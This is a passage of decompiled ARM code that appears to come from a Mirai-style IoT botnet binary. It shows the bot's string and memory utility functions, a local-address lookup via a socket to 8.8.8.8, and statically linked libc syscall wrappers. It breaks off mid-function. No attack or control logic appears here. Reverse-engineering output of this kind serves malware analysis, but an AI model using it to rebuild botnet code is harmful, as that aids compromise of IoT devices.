  int iVar1;
  
  if (*param_1 == '\0') {
    return;
  }
  iVar1 = 0;
  do {
    iVar1 = iVar1 + 1;
  } while (param_1[iVar1] != '\0');
  return;
}

// ---- util_strcpy @ 000178a0 ----

int util_strcpy(char *param_1,char *param_2)

{
  char cVar1;
  int iVar2;
  int iVar3;
  
  cVar1 = *param_2;
  if (cVar1 == '\0') {
    iVar2 = 0;
    iVar3 = iVar2;
  }
  else {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
      iVar3 = iVar2;
    } while (param_2[iVar2] != '\0');
  }
  while( true ) {
    iVar2 = iVar2 + -1;
    *param_1 = cVar1;
    if (iVar2 == -1) break;
    param_2 = param_2 + 1;
    cVar1 = *param_2;
    param_1 = param_1 + 1;
  }
  return iVar3;
}

// ---- util_memcpy @ 000178e8 ----

void util_memcpy(int param_1,int param_2,int param_3)

{
  int iVar1;
  
  if (param_3 == 0) {
    return;
  }
  iVar1 = 0;
  do {
    *(undefined1 *)(iVar1 + param_1) = *(undefined1 *)(iVar1 + param_2);
    iVar1 = iVar1 + 1;
  } while (iVar1 != param_3);
  return;
}

// ---- util_zero @ 0001790c ----

void util_zero(int param_1,int param_2)

{
  int iVar1;
  
  if (param_2 == 0) {
    return;
  }
  iVar1 = 0;
  do {
    *(undefined1 *)(iVar1 + param_1) = 0;
    iVar1 = iVar1 + 1;
  } while (iVar1 != param_2);
  return;
}

// ---- util_memsearch @ 00017930 ----

int util_memsearch(int param_1,int param_2,int param_3,int param_4)

{
  int iVar1;
  int iVar2;
  
  if ((param_4 <= param_2) && (0 < param_2)) {
    iVar1 = 0;
    iVar2 = 0;
    do {
      if (*(char *)(iVar1 + param_1) == *(char *)(param_3 + iVar2)) {
        iVar2 = iVar2 + 1;
        if (iVar2 == param_4) {
          return iVar1 + 1;
        }
      }
      else {
        iVar2 = 0;
      }
      iVar1 = iVar1 + 1;
    } while (iVar1 != param_2);
  }
  return -1;
}

// ---- util_atoi @ 0001799c ----

uint util_atoi(byte *param_1,int param_2)

{
  bool bVar1;
  uint uVar2;
  uint uVar3;
  int extraout_r1;
  uint uVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  byte *pbVar8;
  byte *pbVar9;
  undefined4 uVar10;
  int iVar11;
  
  do {
    do {
      pbVar8 = param_1;
      param_1 = pbVar8 + 1;
      uVar6 = (uint)*pbVar8;
    } while (uVar6 == 9 || uVar6 == 0x20);
  } while (uVar6 == 10);
  if (uVar6 == 0x2d) {
    pbVar9 = pbVar8 + 2;
    uVar6 = (uint)*param_1;
    uVar10 = 0x80000000;
    bVar1 = true;
  }
  else {
    pbVar9 = param_1;
    if (uVar6 == 0x2b) {
      pbVar9 = pbVar8 + 2;
      uVar6 = (uint)*param_1;
    }
    uVar10 = 0x7fffffff;
    bVar1 = false;
  }
  __aeabi_uidivmod(uVar10,param_2);
  uVar2 = __aeabi_uidiv(uVar10,param_2);
  uVar3 = 0;
  iVar11 = 0;
  do {
    uVar4 = uVar6 - 0x61;
    iVar5 = uVar6 - 0x30;
    uVar7 = uVar6 - 0x41;
    if (9 < uVar6 - 0x30) {
      if (0x19 >= uVar7) {
        uVar4 = uVar7;
      }
      if (0x19 < uVar4) {
LAB_00017a9c:
        if (iVar11 < 0) {
          if (bVar1) {
            uVar3 = 0x80000000;
          }
          else {
            uVar3 = 0x7fffffff;
          }
        }
        else if (bVar1) {
          uVar3 = -uVar3;
        }
        return uVar3;
      }
      if (0x19 < uVar7) {
        iVar5 = 0x57;
      }
      else {
        iVar5 = 0x37;
      }
      iVar5 = uVar6 - iVar5;
    }
    if (param_2 <= iVar5) goto LAB_00017a9c;
    if ((uVar2 < uVar3 || iVar11 < 0) || (iVar11 = 1, extraout_r1 < iVar5 && uVar3 == uVar2)) {
      uVar6 = (uint)*pbVar9;
      iVar11 = -1;
      pbVar9 = pbVar9 + 1;
    }
    else {
      uVar3 = param_2 * uVar3 + iVar5;
      uVar6 = (uint)*pbVar9;
      pbVar9 = pbVar9 + 1;
    }
  } while( true );
}

// ---- util_local_addr @ 00017ad8 ----

undefined4 util_local_addr(void)

{
  int *piVar1;
  int __fd;
  undefined4 uVar2;
  sockaddr local_24;
  socklen_t local_14;
  
  local_14 = 0x10;
  piVar1 = __GI___errno_location();
  *piVar1 = 0;
  __fd = socket(2,2,0);
  if (__fd == -1) {
    local_24.sa_data[2] = '\0';
    local_24.sa_data[3] = '\0';
    local_24.sa_data[4] = '\0';
    local_24.sa_data[5] = '\0';
  }
  else {
    builtin_strncpy(local_24.sa_data + 2,"\b\b\b\b",4);
    local_24.sa_family = 2;
    local_24.sa_data[0] = '\0';
    local_24.sa_data[1] = '5';
    connect(__fd,&local_24,0x10);
    getsockname(__fd,&local_24,&local_14);
    close(__fd);
  }
  uVar2._0_1_ = local_24.sa_data[2];
  uVar2._1_1_ = local_24.sa_data[3];
  uVar2._2_1_ = local_24.sa_data[4];
  uVar2._3_1_ = local_24.sa_data[5];
  return uVar2;
}

// ---- util_stristr @ 00017b6c ----

int util_stristr(byte *param_1,int param_2,char *param_3)

{
  byte *pbVar1;
  byte *pbVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  
  if (*param_3 == '\0') {
    iVar5 = 0;
  }
  else {
    iVar5 = 0;
    do {
      iVar5 = iVar5 + 1;
    } while (param_3[iVar5] != '\0');
  }
  iVar3 = 0;
  pbVar1 = param_1;
  do {
    while( true ) {
      if (param_2 < 1) {
        return -1;
      }
      pbVar2 = pbVar1 + 1;
      uVar6 = (uint)*pbVar1;
      uVar4 = (uint)(byte)param_3[iVar3];
      if (uVar6 - 0x41 < 0x1a) {
        uVar6 = uVar6 | 0x60;
      }
      if (uVar4 - 0x41 < 0x1a) {
        uVar4 = uVar4 | 0x60;
      }
      pbVar1 = pbVar2;
      if (uVar6 == uVar4) break;
      iVar3 = 0;
      param_2 = param_2 + -1;
    }
    iVar3 = iVar3 + 1;
    param_2 = param_2 + -1;
  } while (iVar5 != iVar3);
  return (int)pbVar2 - (int)param_1;
}

// ---- util_strcmp @ 00017bfc ----

undefined4 util_strcmp(char *param_1,char *param_2)

{
  int iVar1;
  int iVar2;
  bool bVar3;
  
  if (*param_1 == '\0') {
    iVar2 = 0;
  }
  else {
    iVar2 = 0;
    do {
      iVar2 = iVar2 + 1;
    } while (param_1[iVar2] != '\0');
  }
  if (*param_2 == '\0') {
    iVar1 = 0;
  }
  else {
    iVar1 = 0;
    do {
      iVar1 = iVar1 + 1;
    } while (param_2[iVar1] != '\0');
  }
  if (iVar2 == iVar1) {
    while( true ) {
      bVar3 = iVar2 == 0;
      iVar2 = iVar2 + -1;
      if (bVar3) {
        return 1;
      }
      if (*param_1 != *param_2) break;
      param_1 = param_1 + 1;
      param_2 = param_2 + 1;
    }
  }
  return 0;
}

// ---- util_strncmp @ 00017c7c ----

undefined4 util_strncmp(char *param_1,char *param_2,int param_3)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  bool bVar5;
  
  if (*param_1 == '\0') {
    iVar4 = 0;
  }
  else {
    iVar4 = 0;
    do {
      iVar4 = iVar4 + 1;
    } while (param_1[iVar4] != '\0');
  }
  if (*param_2 == '\0') {
    iVar3 = 0;
  }
  else {
    iVar3 = 0;
    do {
      iVar3 = iVar3 + 1;
    } while (param_2[iVar3] != '\0');
  }
  iVar1 = iVar3 - param_3;
  if (param_3 <= iVar3) {
    iVar1 = iVar4 - param_3;
    iVar3 = iVar4;
  }
  if (iVar1 < 0 == SBORROW4(iVar3,param_3)) {
    while (bVar5 = param_3 != 0, param_3 = param_3 + -1, bVar5) {
      if (*param_1 != *param_2) goto LAB_00017cfc;
      param_1 = param_1 + 1;
      param_2 = param_2 + 1;
    }
    uVar2 = 1;
  }
  else {
LAB_00017cfc:
    uVar2 = 0;
  }
  return uVar2;
}

// ---- util_itoa @ 00017d10 ----

char * util_itoa(uint param_1,int param_2,char *param_3)

{
  char *pcVar1;
  int extraout_r1;
  int iVar2;
  uint uVar3;
  char *pcVar4;
  char cVar5;
  int iVar6;
  char acStack_43 [34];
  undefined1 local_21;
  
  if (param_3 != (char *)0x0) {
    if (param_1 == 0) {
      *param_3 = '0';
      param_3[1] = '\0';
    }
    else {
      uVar3 = param_1 >> 0x1f;
      if (param_2 != 10) {
        uVar3 = 0;
      }
      local_21 = 0;
      if (uVar3 != 0) {
        param_1 = -param_1;
      }
      iVar2 = 0x20;
      do {
        iVar6 = iVar2;
        __aeabi_uidivmod(param_1,param_2);
        cVar5 = (char)extraout_r1 + '0';
        if (9 < extraout_r1) {
          cVar5 = (char)extraout_r1 + '7';
        }
        acStack_43[iVar6 + 1] = cVar5;
        param_1 = __aeabi_uidiv(param_1,param_2);
        iVar2 = iVar6 + -1;
      } while (param_1 != 0);
      if (uVar3 != 0) {
        acStack_43[iVar6] = '-';
        iVar6 = iVar6 + -1;
      }
      pcVar4 = acStack_43 + iVar6 + 1;
      pcVar1 = param_3;
      if (acStack_43[iVar6 + 1] == '\0') {
        iVar2 = 0;
      }
      else {
        iVar2 = 0;
        do {
          iVar2 = iVar2 + 1;
        } while (pcVar4[iVar2] != '\0');
      }
      do {
        iVar2 = iVar2 + -1;
        *pcVar1 = *pcVar4;
        pcVar1 = pcVar1 + 1;
        pcVar4 = pcVar4 + 1;
      } while (iVar2 != -1);
    }
  }
  return param_3;
}

// ---- __aeabi_uidiv @ 00017e0c ----

uint __aeabi_uidiv(uint param_1,uint param_2)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  bool bVar4;
  
  if (param_2 - 1 == 0) {
    return param_1;
  }
  if (param_2 == 0) {
    __div0();
    return 0;
  }
  if (param_1 <= param_2) {
    return (uint)(param_1 == param_2);
  }
  if ((param_2 & param_2 - 1) == 0) {
    if (param_2 < 0x10000) {
      iVar2 = 0;
    }
    else {
      param_2 = param_2 >> 0x10;
      iVar2 = 0x10;
    }
    if (0xff < param_2) {
      param_2 = param_2 >> 8;
      iVar2 = iVar2 + 8;
    }
    if (0xf < param_2) {
      param_2 = param_2 >> 4;
      iVar2 = iVar2 + 4;
    }
    if (param_2 < 5) {
      uVar3 = iVar2 + (param_2 >> 1);
    }
    else {
      uVar3 = iVar2 + 3;
    }
    return param_1 >> (uVar3 & 0xff);
  }
  if ((param_2 & 0xe0000000) == 0) {
    param_2 = param_2 << 3;
    uVar3 = 8;
  }
  else {
    uVar3 = 1;
  }
  for (; param_2 < 0x10000000 && param_2 < param_1; param_2 = param_2 << 4) {
    uVar3 = uVar3 << 4;
  }
  for (; param_2 < 0x80000000 && param_2 < param_1; param_2 = param_2 << 1) {
    uVar3 = uVar3 << 1;
  }
  uVar1 = 0;
  while( true ) {
    if (param_2 <= param_1) {
      param_1 = param_1 - param_2;
      uVar1 = uVar1 | uVar3;
    }
    if (param_2 >> 1 <= param_1) {
      param_1 = param_1 - (param_2 >> 1);
      uVar1 = uVar1 | uVar3 >> 1;
    }
    if (param_2 >> 2 <= param_1) {
      param_1 = param_1 - (param_2 >> 2);
      uVar1 = uVar1 | uVar3 >> 2;
    }
    if (param_2 >> 3 <= param_1) {
      param_1 = param_1 - (param_2 >> 3);
      uVar1 = uVar1 | uVar3 >> 3;
    }
    bVar4 = param_1 == 0;
    if (!bVar4) {
      uVar3 = uVar3 >> 4;
      bVar4 = uVar3 == 0;
    }
    if (bVar4) break;
    param_2 = param_2 >> 4;
  }
  return uVar1;
}

// ---- __aeabi_uidivmod @ 00017f08 ----

void __aeabi_uidivmod(void)

{
  __aeabi_uidiv();
  return;
}

// ---- __divsi3 @ 00017f20 ----

uint __divsi3(uint param_1,uint param_2)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  bool bVar7;
  
  uVar6 = param_1 ^ param_2;
  if (param_2 == 0) {
    __div0();
    return 0;
  }
  uVar4 = param_2;
  if ((int)param_2 < 0) {
    uVar4 = -param_2;
  }
  if (uVar4 - 1 == 0) {
    if ((int)param_2 < 0) {
      param_1 = -param_1;
    }
    return param_1;
  }
  uVar5 = param_1;
  if ((int)param_1 < 0) {
    uVar5 = -param_1;
  }
  if (uVar5 <= uVar4) {
    if (uVar5 < uVar4) {
      param_1 = 0;
    }
    if (uVar5 == uVar4) {
      param_1 = (int)uVar6 >> 0x1f | 1;
    }
    return param_1;
  }
  if ((uVar4 & uVar4 - 1) == 0) {
    if (uVar4 < 0x10000) {
      iVar3 = 0;
    }
    else {
      uVar4 = uVar4 >> 0x10;
      iVar3 = 0x10;
    }
    if (0xff < uVar4) {
      uVar4 = uVar4 >> 8;
      iVar3 = iVar3 + 8;
    }
    if (0xf < uVar4) {
      uVar4 = uVar4 >> 4;
      iVar3 = iVar3 + 4;
    }
    if (uVar4 < 5) {
      uVar4 = iVar3 + (uVar4 >> 1);
    }
    else {
      uVar4 = iVar3 + 3;
    }
    uVar5 = uVar5 >> (uVar4 & 0xff);
    if ((int)uVar6 < 0) {
      uVar5 = -uVar5;
    }
    return uVar5;
  }
  if ((uVar4 & 0xe0000000) == 0) {
    uVar4 = uVar4 << 3;
    uVar2 = 8;
  }
  else {
    uVar2 = 1;
  }
  for (; uVar4 < 0x10000000 && uVar4 < uVar5; uVar4 = uVar4 << 4) {
    uVar2 = uVar2 << 4;
  }
  for (; uVar4 < 0x80000000 && uVar4 < uVar5; uVar4 = uVar4 << 1) {
    uVar2 = uVar2 << 1;
  }
  uVar1 = 0;
  while( true ) {
    if (uVar4 <= uVar5) {
      uVar5 = uVar5 - uVar4;
      uVar1 = uVar1 | uVar2;
    }
    if (uVar4 >> 1 <= uVar5) {
      uVar5 = uVar5 - (uVar4 >> 1);
      uVar1 = uVar1 | uVar2 >> 1;
    }
    if (uVar4 >> 2 <= uVar5) {
      uVar5 = uVar5 - (uVar4 >> 2);
      uVar1 = uVar1 | uVar2 >> 2;
    }
    if (uVar4 >> 3 <= uVar5) {
      uVar5 = uVar5 - (uVar4 >> 3);
      uVar1 = uVar1 | uVar2 >> 3;
    }
    bVar7 = uVar5 == 0;
    if (!bVar7) {
      uVar2 = uVar2 >> 4;
      bVar7 = uVar2 == 0;
    }
    if (bVar7) break;
    uVar4 = uVar4 >> 4;
  }
  if ((int)uVar6 < 0) {
    uVar1 = -uVar1;
  }
  return uVar1;
}

// ---- __aeabi_idivmod @ 0001804c ----

void __aeabi_idivmod(void)

{
  __divsi3();
  return;
}

// ---- __div0 @ 00018064 ----

void __div0(void)

{
  raise(8);
  return;
}

// ---- __fcntl_nocancel @ 00018078 ----

uint __fcntl_nocancel(uint param_1,int param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r2_00;
  int iVar2;
  int extraout_r3;
  int iVar3;
  int extraout_r3_00;
  
  if (param_2 - 0xcU < 3) {
    software_interrupt(0);
    if (param_1 < 0xfffff001) {
      return param_1;
    }
    iVar1 = __aeabi_read_tp();
    iVar3 = *(int *)(extraout_r3 + 0x180c4);
    iVar2 = extraout_r2;
  }
  else {
    software_interrupt(0);
    if (param_1 < 0xfffff001) {
      return param_1;
    }
    iVar1 = __aeabi_read_tp();
    iVar3 = *(int *)(extraout_r3_00 + 0x180f0);
    iVar2 = extraout_r2_00;
  }
  *(int *)(iVar1 + iVar3) = -iVar2;
  return 0xffffffff;
}

// ---- fcntl @ 00018110 ----

int fcntl(int __fd,int __cmd,...)

{
  int iVar1;
  undefined4 uVar2;
  int extraout_r2;
  undefined4 extraout_r2_00;
  int extraout_r3;
  int extraout_r3_00;
  
  if ((*(int *)(DAT_000181f4 + 0x18128 + DAT_000181f8) == 0) || (__cmd != 7 && __cmd != 0xe)) {
    software_interrupt(0);
    if (0xfffff000 < (uint)__fd) {
      iVar1 = __aeabi_read_tp(__fd,__cmd,__fd,DAT_000181fc);
      *(int *)(iVar1 + *(int *)(extraout_r3 + 0x18184)) = -extraout_r2;
      __fd = -1;
    }
  }
  else {
    uVar2 = __libc_enable_asynccancel();
    software_interrupt(0);
    if (0xfffff000 < (uint)__fd) {
      iVar1 = __aeabi_read_tp(__fd,__cmd,-__fd,DAT_00018200);
      *(undefined4 *)(iVar1 + *(int *)(extraout_r3_00 + 0x181d0)) = extraout_r2_00;
      __fd = -1;
    }
    __libc_disable_asynccancel(uVar2);
  }
  return __fd;
}

// ---- getppid @ 00018204 ----
__pid_t getppid(void)

{
  __pid_t in_r0;
  
  software_interrupt(0);
  return in_r0;
}

// ---- ioctl @ 00018218 ----

int ioctl(int __fd,ulong __request,...)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 extraout_r2;
  undefined4 extraout_r2_00;
  int extraout_r3;
  int extraout_r3_00;
  
  if (*(int *)(DAT_000182e8 + 0x18230 + DAT_000182ec) == 0) {
    software_interrupt(0);
    if (0xfffff000 < (uint)__fd) {
      iVar1 = __aeabi_read_tp(__fd,__request,-__fd,*(undefined4 *)(DAT_000182f0 + 0x18278));
      *(undefined4 *)(iVar1 + extraout_r3) = extraout_r2;
      __fd = -1;
    }
  }
  else {
    uVar2 = __libc_enable_asynccancel();
    software_interrupt(0);
    if (0xfffff000 < (uint)__fd) {
      iVar1 = __aeabi_read_tp(__fd,__request,-__fd,*(undefined4 *)(DAT_000182f4 + 0x182c0));
      *(undefined4 *)(iVar1 + extraout_r3_00) = extraout_r2_00;
      __fd = -1;
    }
    __libc_disable_asynccancel(uVar2);
  }
  return __fd;
}

// ---- kill @ 000182f8 ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  undefined4 extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__pid) {
    iVar1 = __aeabi_read_tp(__pid,__sig,-__pid,*(undefined4 *)(DAT_0001832c + 0x1831c));
    *(undefined4 *)(iVar1 + extraout_r3) = extraout_r2;
    __pid = -1;
  }
  return __pid;
}

// ---- lstat @ 00018330 ----

int lstat(char *__file,stat *__buf)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  undefined1 auStack_70 [104];
  
  software_interrupt(0);
  if (__file < (char *)0xfffff001) {
    if (__file == (char *)0x0) {
      __xstat32_conv(auStack_70,__buf,0);
    }
  }
  else {
    iVar1 = __aeabi_read_tp();
    __file = (char *)0xffffffff;
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x18364)) = -extraout_r2;
  }
  return (int)__file;
}

// ---- prctl @ 00018394 ----

int prctl(int __option,...)

{
  int iVar1;
  undefined4 in_r1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__option) {
    iVar1 = __aeabi_read_tp(__option,in_r1,__option,DAT_000183d4);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x183c4)) = -extraout_r2;
    __option = -1;
  }
  return __option;
}

// ---- readlink @ 000183d8 ----

ssize_t readlink(char *__path,char *__buf,size_t __len)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if ((char *)0xfffff000 < __path) {
    iVar1 = __aeabi_read_tp(__path,__buf,__path,DAT_00018414);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x18404)) = -extraout_r2;
    __path = (char *)0xffffffff;
  }
  return (ssize_t)__path;
}

// ---- __syscall_select @ 00018418 ----

uint __syscall_select(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_00018458);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x18448)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- select @ 0001845c ----

int select(int __nfds,fd_set *__readfds,fd_set *__writefds,fd_set *__exceptfds,timeval *__timeout)

{
  int iVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_000184d8 + 0x18470 + DAT_000184dc) == 0) {
    iVar1 = __syscall_select();
    return iVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  iVar1 = __syscall_select(__nfds,__readfds,__writefds,__exceptfds,__timeout);
  __libc_disable_asynccancel(uVar2);
  return iVar1;
}

// ---- setsid @ 000184e0 ----
__pid_t setsid(void)

{
  uint in_r0;
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < in_r0) {
    iVar1 = __aeabi_read_tp();
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1850c)) = -extraout_r2;
    in_r0 = 0xffffffff;
  }
  return in_r0;
}

// ---- sigprocmask @ 00018520 ----

int sigprocmask(int __how,sigset_t *__set,sigset_t *__oset)

{
  int iVar1;
  undefined4 extraout_r2;
  int extraout_r3;
  uint local_10;
  uint uStack_c;
  
  if ((__set != (sigset_t *)0x0) && (((int)__set->__val[0] < 0 || ((__set->__val[1] & 1) != 0)))) {
    uStack_c = __set->__val[1] & 0xfffffffe;
    local_10 = __set->__val[0] & 0x7fffffff;
    __set = (sigset_t *)&local_10;
  }
  software_interrupt(0);
  if (0xfffff000 < (uint)__how) {
    iVar1 = __aeabi_read_tp(__how,__set,-__how,*(undefined4 *)(DAT_000185a8 + 0x18594));
    *(undefined4 *)(iVar1 + extraout_r3) = extraout_r2;
    __how = -1;
  }
  return __how;
}

// ---- stat @ 000185ac ----

int stat(char *__file,stat *__buf)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  undefined1 auStack_70 [104];
  
  software_interrupt(0);
  if (__file < (char *)0xfffff001) {
    if (__file == (char *)0x0) {
      __xstat32_conv(auStack_70,__buf,0);
    }
  }
  else {
    iVar1 = __aeabi_read_tp();
    __file = (char *)0xffffffff;
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x185e0)) = -extraout_r2;
  }
  return (int)__file;
}

// ---- time @ 00018610 ----

time_t time(time_t *__timer)

{
  timeval local_10;
  
  gettimeofday(&local_10,(__timezone_ptr_t)0x0);
  if (__timer != (time_t *)0x0) {
    *__timer = local_10.tv_sec;
  }
  return local_10.tv_sec;
}

// ---- __xstat64_conv @ 00018640 ----

void __xstat64_conv(undefined4 *param_1,undefined4 *param_2)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  
  memset(param_2,0,0x68);
  uVar1 = param_1[1];
  *param_2 = *param_1;
  param_2[1] = uVar1;
  param_2[3] = param_1[3];
  uVar2 = param_1[0x19];
  uVar1 = param_1[0xe];
  param_2[0x18] = param_1[0x18];
  param_2[0x19] = uVar2;
  uVar5 = param_1[6];
  uVar6 = param_1[7];
  param_2[0xe] = uVar1;
  uVar2 = param_1[8];
  uVar3 = param_1[9];
  uVar1 = param_1[0x13];
  param_2[0x12] = param_1[0x12];
  param_2[0x13] = uVar1;
  param_2[8] = uVar2;
  param_2[9] = uVar3;
  uVar3 = param_1[0xc];
  uVar4 = param_1[0xd];
  uVar1 = param_1[0x15];
  uVar2 = param_1[4];
  param_2[0x14] = param_1[0x14];
  param_2[0x15] = uVar1;
  param_2[0xc] = uVar3;
  param_2[0xd] = uVar4;
  param_2[4] = uVar2;
  uVar1 = param_1[0x16];
  uVar2 = param_1[0x17];
  uVar3 = param_1[0x10];
  uVar4 = param_1[0x11];
  param_2[5] = param_1[5];
  param_2[6] = uVar5;
  param_2[7] = uVar6;
  param_2[0x10] = uVar3;
  param_2[0x11] = uVar4;
  param_2[0x16] = uVar1;
  param_2[0x17] = uVar2;
  return;
}

// ---- __xstat32_conv @ 0001870c ----

void __xstat32_conv(undefined4 *param_1,undefined4 *param_2)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  
  memset(param_2,0,0x58);
  uVar1 = param_1[1];
  *param_2 = *param_1;
  param_2[1] = uVar1;
  uVar2 = param_1[9];
  uVar1 = param_1[0x18];
  param_2[8] = param_1[8];
  param_2[9] = uVar2;
  param_2[3] = uVar1;
  uVar3 = param_1[6];
  uVar4 = param_1[7];
  param_2[0xb] = param_1[0xc];
  uVar1 = param_1[0xe];
  param_2[0xd] = param_1[0x10];
  param_2[0xc] = uVar1;
  uVar1 = param_1[0x13];
  param_2[0xe] = param_1[0x12];
  param_2[0xf] = uVar1;
  uVar1 = param_1[0x15];
  param_2[0x10] = param_1[0x14];
  param_2[0x11] = uVar1;
  param_2[4] = param_1[4];
  uVar2 = param_1[5];
  uVar1 = param_1[0x17];
  param_2[0x12] = param_1[0x16];
  param_2[0x13] = uVar1;
  param_2[5] = uVar2;
  param_2[6] = uVar3;
  param_2[7] = uVar4;
  return;
}

// ---- closedir @ 000187b8 ----

int closedir(DIR *__dirp)

{
  int iVar1;
  undefined4 in_r1;
  int extraout_r2;
  int extraout_r2_00;
  uint extraout_r3;
  int extraout_r3_00;
  uint uVar2;
  int iVar3;
  undefined1 auStack_28 [16];
  
  iVar3 = DAT_000188ac + 0x187d8;
  if (*(int *)__dirp == -1) {
    iVar3 = __aeabi_read_tp(__dirp,in_r1,DAT_000188b0);
    *(uint *)(iVar3 + *(int *)(extraout_r2 + 0x187e8)) = extraout_r3 + 10;
    uVar2 = extraout_r3;
  }
  else {
    (**(code **)(iVar3 + DAT_000188b8))
              (auStack_28,*(undefined4 *)(iVar3 + DAT_000188b4),__dirp + 0x18);
    (**(code **)(iVar3 + DAT_000188bc))(__dirp + 0x18);
    iVar1 = DAT_000188c0;
    uVar2 = *(uint *)__dirp;
    *(undefined4 *)__dirp = 0xffffffff;
    (**(code **)(iVar3 + iVar1))(auStack_28,1);
    free(*(void **)(__dirp + 0xc));
    free(__dirp);
    software_interrupt(0);
    if (0xfffff000 < uVar2) {
      iVar3 = __aeabi_read_tp();
      *(int *)(iVar3 + *(int *)(extraout_r3_00 + 0x18890)) = -extraout_r2_00;
      uVar2 = 0xffffffff;
    }
  }
  return uVar2;
}

// ---- fd_to_DIR @ 000188c8 ----

undefined4 * fd_to_DIR(undefined4 param_1,uint param_2)

{
  undefined4 *__ptr;
  void *pvVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  int iVar8;
  
  __ptr = (undefined4 *)malloc(0x30);
  iVar8 = DAT_00018990 + 0x188f0;
  if (__ptr != (undefined4 *)0x0) {
    uVar5 = 0;
    __ptr[1] = 0;
    __ptr[4] = 0;
    __ptr[2] = 0;
    if (param_2 < 0x200) {
      uVar5 = 0x200;
    }
    __ptr[5] = param_2;
    if (param_2 < 0x200) {
      __ptr[5] = uVar5;
    }
    *__ptr = param_1;
    pvVar1 = calloc(1,__ptr[5]);
    __ptr[3] = pvVar1;
    if (pvVar1 == (void *)0x0) {
      free(__ptr);
      __ptr = (undefined4 *)0x0;
    }
    else {
      puVar6 = (undefined4 *)(iVar8 + DAT_00018994);
      uVar2 = puVar6[1];
      uVar4 = puVar6[2];
      uVar7 = puVar6[3];
      uVar5 = puVar6[4];
      uVar3 = puVar6[5];
      __ptr[6] = *puVar6;
      __ptr[7] = uVar2;
      __ptr[8] = uVar4;
      __ptr[9] = uVar7;
      __ptr[10] = uVar5;
      __ptr[0xb] = uVar3;
    }
  }
  return __ptr;
}

// ---- opendir @ 00018998 ----

DIR * opendir(char *__name)

{
  int iVar1;
  DIR *pDVar2;
  int extraout_r2;
  int extraout_r3;
  int extraout_r3_00;
  undefined8 uVar3;
  stat sStack_60;
  
  software_interrupt(0);
  if (__name < (char *)0xfffff001) {
    if (-1 < (int)__name) {
      iVar1 = fstat((int)__name,&sStack_60);
      if (-1 < iVar1) {
        __fcntl_nocancel(__name,2,1);
        pDVar2 = (DIR *)fd_to_DIR(__name,sStack_60.st_blksize);
        if (pDVar2 != (DIR *)0x0) {
          return pDVar2;
        }
        software_interrupt(0);
        uVar3 = __aeabi_read_tp(__name);
        *(undefined4 *)((int)uVar3 + *(int *)(extraout_r3_00 + 0x18a3c)) = 0xc;
        return (DIR *)((ulonglong)uVar3 >> 0x20);
      }
      software_interrupt(0);
    }
  }
  else {
    iVar1 = __aeabi_read_tp(__name,DAT_00018a50,__name,DAT_00018a54);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x189c8)) = -extraout_r2;
  }
  return (DIR *)0x0;
}

// ---- fdopendir @ 00018a5c ----

DIR * fdopendir(int __fd)

{
  int iVar1;
  uint uVar2;
  DIR *pDVar3;
  int extraout_r2;
  int iVar4;
  int extraout_r2_00;
  int iVar5;
  int extraout_r3;
  stat sStack_68;
  
  iVar1 = fstat(__fd,&sStack_68);
  if (iVar1 == 0) {
    if ((sStack_68.st_mode & 0xf000) == 0x4000) {
      uVar2 = fcntl(__fd,3);
      if (uVar2 == 0xffffffff) {
        return (DIR *)0x0;
      }
      if ((uVar2 & 3) != 1) {
        pDVar3 = (DIR *)fd_to_DIR(__fd,sStack_68.st_blksize);
        return pDVar3;
      }
      iVar1 = __aeabi_read_tp();
      iVar4 = *(int *)(extraout_r2_00 + 0x18ad0);
      iVar5 = extraout_r3 + 0x15;
    }
    else {
      iVar1 = __aeabi_read_tp();
      iVar4 = *(int *)(extraout_r2 + 0x18a98);
      iVar5 = 0x14;
    }
    *(int *)(iVar1 + iVar4) = iVar5;
  }
  return (DIR *)0x0;
}

// ---- readdir @ 00018b0c ----

dirent * readdir(DIR *__dirp)

{
  int iVar1;
  int iVar2;
  dirent *pdVar3;
  int iVar4;
  undefined1 auStack_28 [20];
  
  iVar4 = DAT_00018be0 + 0x18b20;
  (**(code **)(iVar4 + DAT_00018be8))
            (auStack_28,*(undefined4 *)(iVar4 + DAT_00018be4),__dirp + 0x18);
  (**(code **)(iVar4 + DAT_00018bec))(__dirp + 0x18);
  do {
    if (*(uint *)(__dirp + 8) <= *(uint *)(__dirp + 4)) {
